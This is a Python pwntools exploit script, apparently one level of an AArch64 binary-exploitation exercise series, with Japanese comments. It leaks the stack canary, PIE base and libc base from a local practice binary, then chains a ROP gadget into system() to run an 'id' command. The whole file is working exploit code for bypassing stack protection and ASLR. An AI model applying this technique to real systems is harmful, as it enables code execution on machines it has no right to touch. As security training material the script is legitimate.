"""read() リークから libc に落として system(cmd)（Lv10）。"""

from .common import *  # noqa: F401,F403

def run_level10() -> bool:
    """read() から libc を漏らして ret2libc。x86_64 版 Lv3 の「libc に落とす」に相当する。

    1) 257 バイトで canary[1..7] と x29（スタック）を同時に漏らす（13 バイト）
       x29 は main のフレームポインタで、buf = x29 + 8
    2) 272 バイトで x30（PIE）を漏らす
    3) 288 バイトで buf+288（main の保存 x30 = libc の戻り先）を漏らす
    4) gadget_set_x0 で x0=buf（コマンド文字列）, x30=system にして system(cmd) を呼ぶ
    """
    elf = ELF("./hello_aarch64_read", checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)
    # 空白を ${IFS} にして 1 トークンで送る。シェルが動けば展開されて
    # "PWNED_LIBC_AARCH64 OK" が出るが、動かない場合の echo は ${IFS} のままなので
    # マーカー入りの文字列がそのまま現れない（echo による偽陽性を防ぐ）。
    cmd = b"id;uname${IFS}-m;echo${IFS}PWNED_LIBC_AARCH64${IFS}OK"

    for attempt in range(1, 21):
        io = process("./hello_aarch64_read", stdout=PIPE)

        # 1) canary + x29
        io.send(b"A" * 256 + b"\x41")
        leak = recv_leak(io)[257:]
        if len(leak) < 13:
            io.close()
            continue
        canary = b"\x00" + leak[:7]
        # スタック上のバッファを指す必要はない。引数はバイナリ内の文字列（.data の
        # cmd_rop）を使う。x29 はログ用に読むだけ。
        buf = int.from_bytes(leak[7:13], "little")

        # 2) x30 -> PIE
        io.send(b"A" * 256 + b"\x41" + canary[1:] + b"B" * 8)
        l2 = recv_leak(io)[272:]
        if len(l2) < 6:
            io.close()
            continue
        pie = pie_from_ret(elf, int.from_bytes(l2[:6], "little"))
        if pie & 0xFFF or pie == 0:
            io.close()
            continue

        # 3) buf+288 -> libc
        io.send(b"A" * 256 + b"\x41" + canary[1:] + b"C" * 8 + b"D" * 8 + b"E" * 8)
        l3 = recv_leak(io)[288:]
        if len(l3) < 6:
            io.close()
            continue
        libc_base = int.from_bytes(l3[:6], "little") - LIBC_RET_OFF
        if libc_base & 0xFFF or libc_base == 0:
            log.failure(f"libc ベースがページ境界に乗らない（0x{l3.hex()}）。LIBC_RET_OFF がこの libc と合っていない")
            io.close()
            continue

        # vuln の epilogue 直後の sp は buf+280 で 16 バイト境界に乗っているので、
        # 素の ldp（+16）を使えば system も境界どおりに呼べる。
        win = pie + elf.symbols["gadget_set_x0"]
        cmd_addr = pie + elf.symbols["cmd_lv10"]
        payload = (b"A" * 256 + canary + b"B" * 8 + p64(win)
                   + p64(cmd_addr) + p64(libc_base + libc.symbols["system"]))
        log.success(f"canary={canary.hex()} pie={pie:#x} libc={libc_base:#x} cmd={cmd_addr:#x} (attempt {attempt})")

        io.send(payload)
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
        print(out[-200:])
        # 注意: コマンド文字列は vuln 側が echo するので、それを判定に使うと
        # system が走っていなくても通ってしまう。id の出力（uid=）で判定する。
        return "uid=" in out
    return False


def run() -> bool:
    return run_level10()
